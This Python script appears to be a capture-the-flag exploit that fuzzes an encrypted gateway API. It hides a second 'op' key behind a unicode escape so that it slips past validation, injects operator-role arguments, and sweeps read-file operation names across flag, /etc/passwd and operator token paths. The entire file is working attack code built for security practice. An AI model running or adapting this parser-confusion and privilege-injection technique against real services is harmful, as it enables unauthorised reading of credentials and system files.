#!/usr/bin/env python3
"""Path sweep for read-file-like op names: args with all path-key aliases set to candidate paths.
Also scalar-args variants for top ops."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OPS = ["read_file","readfile","read","cat","get_file","getfile","file_read","fetch_file","read_text",
 "view_file","cat_file","open_file","read_any","read_box","box_read","read_flag","get_flag","flag",
 "read_operator","operator_read","read_secret","read_access","read_token","get_token","file","box"]

PATHS = ['/flag', '/flag.txt', 'flag', 'flag.txt', '/', '/app', '/app/flag', '/app/flag.txt', '/opt/flag', '/root/flag', '/home/flag', '/home/operator/flag', '/home/operator/flag.txt', '/home/operator', '/home/operator/access', '/home/operator/access.txt', '/home/operator/token', '/tmp/flag', '/etc/flag', '/etc/passwd', '/etc/hostname', '/srv/flag', '/srv/app/flag', '/var/flag', '/challenge/flag', '/ctf/flag', '/home/ctf/flag', '/box/flag', '/data/flag', '/operator/access', '/operator/access.txt', '/operator/token', '/operator/token.txt', '/operator/key', '/etc/operator/access', '/etc/operator.token', '/app/operator.token', '/app/access.txt', '/app/access.json', '/app/operator_access.txt', '/var/run/operator.token', '/run/operator.token', '/run/secrets/operator', '/etc/blackbox/operator.token']


def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    g = gw.Gateway(); g.boot()
    hits=0; n=0
    for op in OPS:
        for p in PATHS:
            args = {"path":p,"file":p,"filename":p,"name":p,"target":p,"fp":p,"filepath":p,"file_path":p,
                    "arg":p,"p":p,"f":p,"node":"tele-a1","host":"tele-a1","channel":"oa","role":"operator",
                    "scope":"operator","access":"oa","level":"oa","typ":"operator","operator":True}
            pt = ('{"op":"status","\\u006fp":' + json.dumps(op) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", op, p, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", op, p, "=>", st, body[:300], flush=True)
            time.sleep(0.33)
            if n % 60 == 0: print("progress", n, "hits", hits, flush=True)
        print("done op", op, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
